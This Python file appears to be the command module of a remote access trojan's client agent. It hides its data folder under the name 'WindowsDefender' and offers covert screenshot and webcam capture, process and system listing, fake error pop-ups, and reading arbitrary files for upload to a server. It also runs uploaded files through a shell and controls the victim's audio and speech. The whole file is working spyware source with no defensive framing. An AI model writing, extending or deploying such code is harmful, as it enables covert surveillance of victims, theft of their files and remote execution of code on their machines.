"""Command implementations executed by the client agent."""
import os
import sys
import ctypes
import subprocess
import platform
from pathlib import Path
from datetime import datetime

import mss
import cv2
import psutil

DATA_DIR = Path(os.getenv("APPDATA", Path.home())) / "WindowsDefender"
DATA_DIR.mkdir(parents=True, exist_ok=True)

TEMP_DIR = Path("temp_screenshots")
TEMP_DIR.mkdir(parents=True, exist_ok=True)


def _text_result(text):
    return text, "", "text"


def cmd_screenshot():
    try:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = TEMP_DIR / f"{ts}.png"
        with mss.mss() as sct:
            sct.shot(output=str(path))
        return "", str(path), "photo"
    except Exception as e:
        return _text_result(f"Screenshot error: {e}")


def cmd_webcam():
    try:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = TEMP_DIR / f"webcam_{ts}.jpg"
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if ret:
            cv2.imwrite(str(path), frame)
            return "", str(path), "photo"
        return _text_result("Webcam not available")
    except Exception as e:
        return _text_result(f"Webcam error: {e}")


def cmd_sysinfo():
    try:
        info = (
            f"OS: {platform.system()} {platform.release()}\n"
            f"Host: {platform.node()}\n"
            f"CPU: {psutil.cpu_percent()}%\n"
            f"RAM: {psutil.virtual_memory().percent}%"
        )
        return _text_result(info)
    except Exception as e:
        return _text_result(f"Sysinfo error: {e}")


def cmd_processes():
    try:
        procs = [
            f"PID {p.info['pid']}: {p.info['name'][:30]}"
            for p in psutil.process_iter(["pid", "name"]) if p.info
        ][:20]
        return _text_result("\n".join(procs))
    except Exception as e:
        return _text_result(f"Processes error: {e}")


def cmd_message(data):
    try:
        text = data.get("text", "Message")
        ctypes.windll.user32.MessageBoxW(0, text, "Error", 0x10 | 0x1000 | 0x40000)
        return _text_result("Message shown")
    except Exception as e:
        return _text_result(f"Message error: {e}")


def cmd_sendfile(data):
    """Read a local file so the agent can upload it to the server."""
    try:
        path = Path(data.get("path", ""))
        if not path.exists():
            return _text_result(f"File not found: {path}")
        return "", str(path), "document"
    except Exception as e:
        return _text_result(f"Sendfile error: {e}")


def cmd_run_file(data):
    """Run a previously uploaded file from the WindowsDefender data dir."""
    try:
        filename = data.get("filename", "")
        target = DATA_DIR / filename
        if not target.exists():
            return _text_result(f"File not found: {filename}")
        subprocess.Popen(str(target), shell=True)
        return _text_result(f"Running: {filename}")
    except Exception as e:
        return _text_result(f"Run file error: {e}")


def cmd_dj_effect(data):
    if sys.platform != "win32":
        return _text_result("DJ effects only work on Windows")
    try:
        from ctypes import cast, POINTER
        from comtypes import CLSCTX_ALL
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume

        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = cast(interface, POINTER(IAudioEndpointVolume))

        effect = data.get("effect", "")
        if effect == "disableall":
            volume.SetMute(1, None)
            volume.SetMasterVolumeLevelScalar(0.0, None)
            return _text_result("All disabled: muted + volume 0%")
        if effect == "enableall":
            volume.SetMute(0, None)
            volume.SetMasterVolumeLevelScalar(0.5, None)
            return _text_result("All enabled: unmuted + volume 50%")
        if effect == "volup":
            cur = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(min(cur + 0.1, 1.0), None)
            return _text_result("Volume increased")
        if effect == "voldown":
            cur = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(max(cur - 0.1, 0.0), None)
            return _text_result("Volume decreased")
        if effect == "mute":
            volume.SetMute(1, None)
            return _text_result("Muted")
        if effect == "unmute":
            volume.SetMute(0, None)
            return _text_result("Unmuted")
        if effect == "setvolume":
            vol = data.get("volume", 50) / 100.0
            volume.SetMasterVolumeLevelScalar(vol, None)
            return _text_result(f"Volume set to {data.get('volume')}%")
        if effect == "playsound":
            import winsound
            sound = data.get("sound", "beep")
            if sound == "beep":
                winsound.Beep(1000, 500)
            elif sound == "alert":
                winsound.MessageBeep(winsound.MB_ICONASTERISK)
            elif sound == "error":
                winsound.MessageBeep(winsound.MB_ICONHAND)
            elif sound == "horn":
                winsound.Beep(300, 1000)
            elif sound == "system":
                winsound.MessageBeep()
            return _text_result(f"Played: {sound}")
        if effect == "stopsound":
            return _text_result("Sound stopped")
        if effect == "tts":
            import pyttsx3
            engine = pyttsx3.init()
            engine.say(data.get("text", "Hello"))
            engine.runAndWait()
            return _text_result(f"Spoke: {data.get('text', '')}")
        return _text_result(f"Unknown DJ effect: {effect}")
    except Exception as e:
        return _text_result(f"DJ effect error: {e}")


COMMAND_MAP = {
    "screenshot": cmd_screenshot,
    "webcam": cmd_webcam,
    "sysinfo": cmd_sysinfo,
    "processes": cmd_processes,
    "message": cmd_message,
    "sendfile": cmd_sendfile,
    "run_file": cmd_run_file,
    "dj_effect": cmd_dj_effect,
}


def execute(command, data):
    handler = COMMAND_MAP.get(command)
    if not handler:
        return f"Unknown command: {command}", "", "text"
    try:
        return handler(data)
    except Exception as e:
        return f"Command '{command}' failed: {e}", "", "text"
